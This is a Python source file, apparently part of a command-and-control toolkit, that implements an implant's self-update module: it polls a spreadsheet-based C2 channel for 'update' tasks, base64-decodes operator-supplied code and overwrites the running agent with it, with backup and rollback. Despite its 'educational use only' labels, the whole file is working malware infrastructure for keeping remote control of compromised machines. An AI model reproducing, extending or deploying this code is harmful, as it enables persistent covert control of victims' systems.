"""
Agent self-update mechanism
Allows C2 to push updates to agents

⚠️ EDUCATIONAL USE ONLY
"""
import os
import sys
import hashlib
import base64
from pathlib import Path
_project_root = str(Path(__file__).parent.parent)
if _project_root not in sys.path:
    sys.path.insert(0, _project_root)

from common.utils import get_timestamp


class SelfUpdater:
    """Handles agent self-update from C2"""

    def __init__(self, agent_path: str = None):
        """
        Initialize self-updater
        agent_path: Path to current agent executable
        """
        if agent_path is None:
            agent_path = str(Path(__file__).parent / "agent.py")

        self.agent_path = os.path.abspath(agent_path)
        self.backup_path = f"{self.agent_path}.backup"
        self.update_path = f"{self.agent_path}.update"

    def get_current_version(self) -> str:
        """
        Get hash of current agent file (used as version)
        Returns: SHA256 hash
        """
        try:
            with open(self.agent_path, 'rb') as f:
                return hashlib.sha256(f.read()).hexdigest()
        except Exception as e:
            print(f"[!] Failed to get current version: {e}")
            return None

    def download_update(self, update_data: bytes) -> tuple[bool, str]:
        """
        Download and verify update from C2
        update_data: New agent code (bytes)
        Returns: (success, message)
        """
        try:
            # Save update to temporary file
            with open(self.update_path, 'wb') as f:
                f.write(update_data)

            # Calculate hash
            update_hash = hashlib.sha256(update_data).hexdigest()

            print(f"[+] Update downloaded: {update_hash}")
            return True, update_hash

        except Exception as e:
            return False, f"Download failed: {e}"

    def verify_update(self, expected_hash: str = None) -> bool:
        """
        Verify update file integrity
        expected_hash: Optional expected SHA256 hash
        """
        if not os.path.exists(self.update_path):
            return False

        try:
            with open(self.update_path, 'rb') as f:
                actual_hash = hashlib.sha256(f.read()).hexdigest()

            if expected_hash:
                return actual_hash == expected_hash

            # Basic syntax check (is it valid Python?)
            try:
                with open(self.update_path, 'r') as f:
                    compile(f.read(), self.update_path, 'exec')
                return True
            except SyntaxError:
                print("[!] Update has syntax errors")
                return False

        except Exception as e:
            print(f"[!] Verification failed: {e}")
            return False

    def backup_current(self) -> bool:
        """Backup current agent before update"""
        try:
            import shutil
            shutil.copy2(self.agent_path, self.backup_path)
            print(f"[+] Backup created: {self.backup_path}")
            return True
        except Exception as e:
            print(f"[!] Backup failed: {e}")
            return False

    def apply_update(self) -> tuple[bool, str]:
        """
        Apply the update (replace current agent with update)
        Returns: (success, message)
        """
        if not os.path.exists(self.update_path):
            return False, "No update file found"

        try:
            # Backup current version
            if not self.backup_current():
                return False, "Backup failed"

            # Verify update
            if not self.verify_update():
                return False, "Update verification failed"

            # Replace agent with update
            import shutil
            shutil.copy2(self.update_path, self.agent_path)

            # Remove update file
            os.remove(self.update_path)

            new_version = self.get_current_version()
            return True, f"Update applied successfully (version: {new_version[:8]})"

        except Exception as e:
            # Try to restore backup on failure
            if os.path.exists(self.backup_path):
                try:
                    shutil.copy2(self.backup_path, self.agent_path)
                    return False, f"Update failed, restored backup: {e}"
                except:
                    return False, f"Update AND restore failed: {e}"

            return False, f"Update failed: {e}"

    def rollback(self) -> tuple[bool, str]:
        """
        Rollback to backup version
        Returns: (success, message)
        """
        if not os.path.exists(self.backup_path):
            return False, "No backup found"

        try:
            import shutil
            shutil.copy2(self.backup_path, self.agent_path)

            version = self.get_current_version()
            return True, f"Rolled back to backup (version: {version[:8]})"

        except Exception as e:
            return False, f"Rollback failed: {e}"

    def clean_backups(self):
        """Remove backup and update files"""
        for path in [self.backup_path, self.update_path]:
            try:
                if os.path.exists(path):
                    os.remove(path)
            except Exception as e:
                print(f"[!] Failed to remove {path}: {e}")


class UpdateManager:
    """Integrates self-update with C2 communication"""

    def __init__(self, sheet_manager, agent_id: str):
        """
        Initialize update manager
        sheet_manager: AgentSheetManager instance
        agent_id: Current agent ID
        """
        self.sheet_manager = sheet_manager
        self.agent_id = agent_id
        self.updater = SelfUpdater()

    def check_for_update(self) -> tuple[bool, dict]:
        """
        Check C2 for available updates
        Returns: (update_available, update_info)
        """
        try:
            # Check Tasks tab for update command
            tasks = self.sheet_manager.get_pending_tasks()

            for task in tasks:
                if task.get('Command') == 'update':
                    # Parse update info from Args
                    # Expected format: "version_hash|base64_encoded_code"
                    args = task.get('Args', '')

                    if '|' in args:
                        version_hash, encoded_code = args.split('|', 1)

                        return True, {
                            'task_id': task.get('Task_ID'),
                            'version': version_hash,
                            'code': encoded_code
                        }

            return False, {}

        except Exception as e:
            print(f"[!] Failed to check for update: {e}")
            return False, {}

    def perform_update(self, update_info: dict) -> tuple[bool, str]:
        """
        Perform the update process
        Returns: (success, message)
        """
        try:
            # Decode update code
            encoded_code = update_info['code']
            update_code = base64.b64decode(encoded_code.encode())

            # Download update
            success, msg = self.updater.download_update(update_code)
            if not success:
                return False, msg

            # Verify against expected hash
            expected_hash = update_info.get('version')
            if expected_hash and not self.updater.verify_update(expected_hash):
                return False, "Hash verification failed"

            # Apply update
            success, msg = self.updater.apply_update()

            # Update task status
            task_id = update_info.get('task_id')
            if task_id:
                status = 'completed' if success else 'failed'
                self.sheet_manager.update_task_status(
                    task_id,
                    status,
                    get_timestamp(),
                    msg
                )

            if success:
                # Clean up backups
                self.updater.clean_backups()

            return success, msg

        except Exception as e:
            return False, f"Update failed: {e}"


# Example usage
if __name__ == '__main__':
    print("=== Self-Update Demo ===\n")

    updater = SelfUpdater()

    print(f"Agent path: {updater.agent_path}")

    # Get current version
    current_version = updater.get_current_version()
    if current_version:
        print(f"Current version: {current_version}")
        print(f"Short hash: {current_version[:8]}")

    print("\n[*] Self-update workflow:")
    print("  1. C2 creates 'update' task with new code")
    print("  2. Agent checks for updates")
    print("  3. Agent downloads and verifies new code")
    print("  4. Agent backs up current version")
    print("  5. Agent applies update")
    print("  6. Agent restarts with new code")

    print("\n[*] Update task format:")
    print("  Command: update")
    print("  Args: <sha256_hash>|<base64_encoded_code>")

    print("\n⚠️  EDUCATIONAL USE ONLY")
    print("   Self-update mechanisms should be carefully secured")
    print("   to prevent malicious code injection")
